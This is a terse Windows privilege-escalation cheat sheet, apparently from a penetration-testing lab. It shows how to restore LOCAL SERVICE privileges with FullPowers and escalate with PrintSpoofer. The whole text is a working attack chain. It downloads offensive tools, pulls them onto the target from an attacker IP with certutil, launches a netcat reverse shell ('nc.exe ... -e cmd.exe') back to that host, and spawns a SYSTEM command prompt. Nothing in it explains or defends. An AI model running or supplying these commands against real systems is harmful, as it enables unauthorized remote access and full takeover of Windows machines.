Priv Esc nt authority\local service | restrore default LOCAL SERVICE privileges

[1] Download file
wget https://github.com/itm4n/FullPowers/releases/download/v0.1/FullPowers.exe
wget https://github.com/dievus/printspoofer/blob/master/PrintSpoofer.exe
wget https://github.com/int0x33/nc.exe/raw/refs/heads/master/nc.exe

[2] Upload file
certutil -urlcache -f http://192.168.45.202:8080/FullPowers.exe C:\Users\Public\Documents\FullPowers.exe
certutil -urlcache -f http://192.168.45.202:8080/nc.exe C:\Users\Public\Documents\nc.exe
certutil -urlcache -f http://192.168.45.202:8080/PrintSpoofer.exe C:\Users\Public\Documents\PrintSpoofer.exe

[3] Check
.\FullPowers.exe -c "cmd /c whoami /priv > C:\Users\Public\Documents\priv2.txt 2>&1" -z
type C:\Users\Public\Documents\priv2.txt

[4] Shell admin
nc -lvnp 8080
.\FullPowers.exe -c "C:\Users\Public\Documents\nc.exe 192.168.45.202 8080 -e cmd.exe" -z
PrintSpoofer.exe -i -c cmd
whoami
